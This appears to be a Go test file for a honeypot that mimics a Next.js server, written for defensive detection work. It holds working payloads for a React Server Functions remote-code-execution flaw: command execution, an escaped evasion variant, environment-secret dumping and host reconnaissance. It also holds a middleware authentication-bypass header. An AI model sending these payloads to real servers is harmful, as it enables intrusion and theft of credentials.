package web

import (
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"slices"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/world"
)

// call sends fields to a server function, as a browser does.
func (b *browser) call(fields ...string) *reply {
	b.t.Helper()
	body := ""
	for i, f := range fields {
		body += fmt.Sprintf("--x\r\nContent-Disposition: form-data; name=\"%d\"\r\n\r\n%s\r\n", i, f)
	}
	return b.do("POST", "/", body+"--x--\r\n", "Next-Action", "x", "Content-Type", "multipart/form-data; boundary=x")
}

// chunk is a field that poses as a part of React's own with a script in it.
func chunk(script string) string {
	b, _ := json.Marshal(map[string]any{"then": "$1:__proto__:then", "status": "resolved_model", "reason": -1, "value": `{"then":"$B1"}`,
		"_response": map[string]any{"_prefix": script, "_formData": map[string]string{"get": "$1:constructor:constructor"}}})
	return string(b)
}

func TestServerFunctions(t *testing.T) {
	b := with(t, "nextjs")
	escaped := ""
	for _, c := range chunk("arguments[1]({digest:process.getBuiltinModule('child_process').execSync('id').toString('hex')})") {
		if c == '{' || c == '}' || c == '"' || c == ':' || c == ',' || c == '-' || c == '1' && strings.HasSuffix(escaped, "-") {
			escaped += string(c)
			continue
		}
		escaped += fmt.Sprintf(`\u%04x`, c)
	}
	escaped = strings.ReplaceAll(escaped, `\u005c`, `\`)
	for name, c := range map[string]struct {
		fields []string
		want   string // in the digest, when it is hex
	}{
		"a promise":    {[]string{chunk(`const no=arguments[1];Promise.all([Function('return import("node:child_process")')(),import('zlib')]).then(([c,z])=>no(Object.assign(new Error('x'),{digest:z.inflateSync(z.deflateSync(c.execSync('id'))).toString('hex')})))`), `"$@0"`}, "uid=33"},
		"escapes":      {[]string{escaped, `"$@0"`}, "uid=33"},
		"the settings": {[]string{chunk(`throw {digest:Buffer.from(Object.entries(process.env).map(e=>e[0]+'='+e[1]).join('\n')).toString('hex')}`), `"$@0"`}, "APP_URL="},
		"looking round": {[]string{chunk(`const fs=require('fs'),os=require('os'),p=require('path');let out=[];
			for(const d of [os.tmpdir(),'/dev/shm','/root']){try{fs.accessSync(d,fs.constants.W_OK);out.push(d)}catch(e){out.push(e.code)}}
			const n=fs.readdirSync(process.cwd(),{withFileTypes:true}).filter(e=>e.isFile()).length>0;
			fs.writeFileSync('/tmp/a.sh','echo '+os.cpus().length);fs.chmodSync('/tmp/a.sh',0o755);
			throw {digest:Buffer.from([...new Set(out),n,os.totalmem()>1e9,/^6\./.test(os.release()),os.networkInterfaces().eth0[0].address,require('child_process').execSync('/tmp/a.sh').toString().trim()>8].join(' ')).toString('hex')}`), `"$@0"`},
			"/tmp /dev/shm EACCES true true true " + b.d.Machine.PrivateIP.String() + " true"},
		"a chunk elsewhere": {[]string{`{"a":"$2"}`, `"$@0"`, chunk("throw {digest:'6f6b'}")}, "ok"},
	} {
		r := b.call(c.fields...)
		_, digest, _ := strings.Cut(r.raw, `1:E{"digest":"`)
		digest, _, _ = strings.Cut(digest, `"`)
		got, err := hex.DecodeString(digest)
		if r.StatusCode != http.StatusInternalServerError || err != nil || !strings.Contains(string(got), c.want) {
			t.Errorf("%s: %d %s %q", name, r.StatusCode, got, r.raw)
		}
		if !r.tagged("CVE-2025-55182") {
			t.Errorf("%s: not recorded: %v", name, r.log)
		}
	}
	// What scanners send to see whether the hole is there, and what is no attack.
	b.check(b.call(`["$1:a:a"]`, `{}`), http.StatusInternalServerError, `E{"digest"`)
	if r := b.call(`["$1:a"]`, `{"a":1}`); r.StatusCode != http.StatusNotFound || r.tagged("react2shell") {
		t.Errorf("%s", r.raw)
	}
	r := b.call(chunk("process.mainModule.require('child_process').execSync('uname')"), `"$@0"`)
	if l := b.commands(r); !slices.Contains(l, "uname") || !slices.Contains(r.of("command")[0].Tags, "CVE-2025-55182") || r.of("command")[0].Data["cwd"] != root {
		t.Errorf("%v %v", l, r.log)
	}
}

// The program that says who it is, and a command that it starts, are the ones that the machine has.
func TestTheProgramItself(t *testing.T) {
	b := install(t, "nextjs", 80)
	r := b.call(chunk(`const ex=c=>require('child_process').execSync(c).toString().trim(),p=process;
		throw {digest:[p.version==ex('node -v'),p.execPath==ex('which node'),ex('ps -o args= -p '+p.pid).slice(0,11),ex('echo $NODE_ENV'),ex('env').includes('SMTP_PASSWORD='+p.env.SMTP_PASSWORD)].join(' ')}`), `"$@0"`)
	b.check(r, http.StatusInternalServerError, "true true next-server production true")
}

// The middleware of a Next.js that knows no better lets by whoever says that it was there already.
func TestMiddleware(t *testing.T) {
	seen := map[bool]bool{}
	for i := 0; len(seen) < 2 && i < 400; i++ {
		m := machine(fmt.Sprint("middle ", i), false)
		skips := nextSkips(world.NextVersion(m))
		if !m.Story.HasOn("nextjs", 80) || m.Story.HasOn("wordpress", 80) || seen[skips] {
			continue
		}
		seen[skips] = true
		b := openAs(t, m, 80)
		at := newSite(b.d, false).own.Dash[0]
		b.check(b.get(at), http.StatusTemporaryRedirect, "Location: /login")
		b.check(b.get(at, "X-Nextjs-Data", "1"), http.StatusOK, "/login")
		code := http.StatusTemporaryRedirect
		if skips {
			code = http.StatusOK
		}
		if r := b.get(at, "X-Middleware-Subrequest", strings.Repeat("middleware:", 5)+"middleware"); r.StatusCode != code {
			t.Errorf("%s: %d", world.NextVersion(m), r.StatusCode)
		} else if !r.tagged("CVE-2025-29927") {
			t.Error("not recorded")
		}
	}
}
